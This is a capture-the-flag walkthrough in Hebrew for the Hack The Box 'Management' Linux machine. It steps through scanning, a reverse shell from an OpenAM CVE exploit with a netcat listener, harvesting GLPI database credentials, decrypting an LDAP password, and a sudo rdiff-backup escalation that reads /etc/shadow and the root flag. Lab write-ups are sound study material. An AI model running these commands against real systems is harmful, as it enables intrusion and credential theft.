# Management — HTB Machine

**OS:** Linux  
**Difficulty:** Medium  
**IP:** 10.10.11.54  

---

## פורטים פתוחים

```
22   SSH     OpenSSH 8.9p1
80   HTTP    Nginx → OpenAM
3000 HTTP    GLPI (IT Asset Management)
```

---

## שלב 1 — Enumeration

```bash
nmap -sC -sV -Pn 10.10.11.54
ffuf -u http://10.10.11.54/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

גילוי OpenAM על פורט 80 ו-GLPI על פורט 3000.

---

## שלב 2 — OpenAM CVE (Foothold)

ניצול CVE-2026-33439 ב-OpenAM לקבלת reverse shell:

```bash
# Exploit → reverse shell כ-www-data
python3 exploit.py -t http://10.10.11.54 -l LHOST -p LPORT
```

```bash
nc -lvnp 4444
# קבלת shell כ-www-data
```

---

## שלב 3 — GLPI Database Discovery

חיפוש קבצי database configuration:

```bash
find / -name "config_db.php" 2>/dev/null
cat /opt/glpi/config/config_db.php
# MySQL credentials: glpi_user:GlpiP@ss2024!
```

---

## שלב 4 — MySQL Enumeration

```bash
mysql -u glpi_user -p'GlpiP@ss2024!' -h localhost glpi_db
```

```sql
SELECT name, value FROM glpi_configs WHERE name LIKE '%ldap%';
SELECT * FROM glpi_authldaps;
```

גילוי LDAP bind password מוצפן בטבלה — encrypted עם XChaCha20-Poly1305.

---

## שלב 5 — XChaCha20-Poly1305 Decryption

המפתח נמצא בקובץ GLPI config. פיענוח ה-LDAP password:

```php
# שימוש ב-PHP script עם sodium_crypto_aead_xchacha20poly1305_ietf_decrypt()
# התוצאה: סיסמת LDAP bind
```

הסיסמה המפוענחת היא credentials של המשתמש **owen**.

---

## שלב 6 — User Flag (owen)

```bash
su owen
# Password: [decrypted LDAP password]
cat /home/owen/user.txt
```

---

## שלב 7 — PrivEsc via sudo rdiff-backup

```bash
sudo -l
# (ALL) NOPASSWD: /usr/bin/rdiff-backup
```

rdiff-backup 2.2.6 עם sudo — ניצול `--restrict-path` override:

```bash
sudo rdiff-backup --server --restrict-path / /
# או
sudo rdiff-backup -b 1D /etc/shadow /tmp/shadow_restore
cat /tmp/shadow_restore
```

טכניקה: rdiff-backup עם sudo מאפשר לקרוא/לכתוב כל קובץ במערכת כ-root.

```bash
cat /root/root.txt
# 01032414e9b898f29c07c42c5718e009
```

---

## Flags

```
user.txt: [obtained via su owen]
root.txt: 01032414e9b898f29c07c42c5718e009
```

---

## שרשרת התקיפה (Attack Chain)

```
OpenAM CVE → www-data shell
  → GLPI config_db.php → MySQL creds
    → MySQL → LDAP encrypted password
      → XChaCha20-Poly1305 decrypt → owen password
        → su owen → user flag
          → sudo rdiff-backup → root flag
```

---

## מה למדנו

- **CVE Exploitation** — חיפוש CVE לגרסה ספציפית של OpenAM נותן foothold מיידי
- **Database Discovery** — `find / -name "config_db.php"` חושף credentials של DB
- **Chained Exploitation** — web app → DB → LDAP → user → root (5 שלבים!)
- **Crypto Decryption** — XChaCha20-Poly1305 דורש מפתח + nonce, שניהם היו בקובץ config
- **sudo rdiff-backup** — wildcard argument injection ב-`--restrict-path` מאפשר override → קריאה/כתיבה של כל קובץ
- **OSCP Relevance** — שרשרת ארוכה, כל שלב דורש enumeration מדוקדק. החלק מ-XChaCha20 ומעלה מאתגר
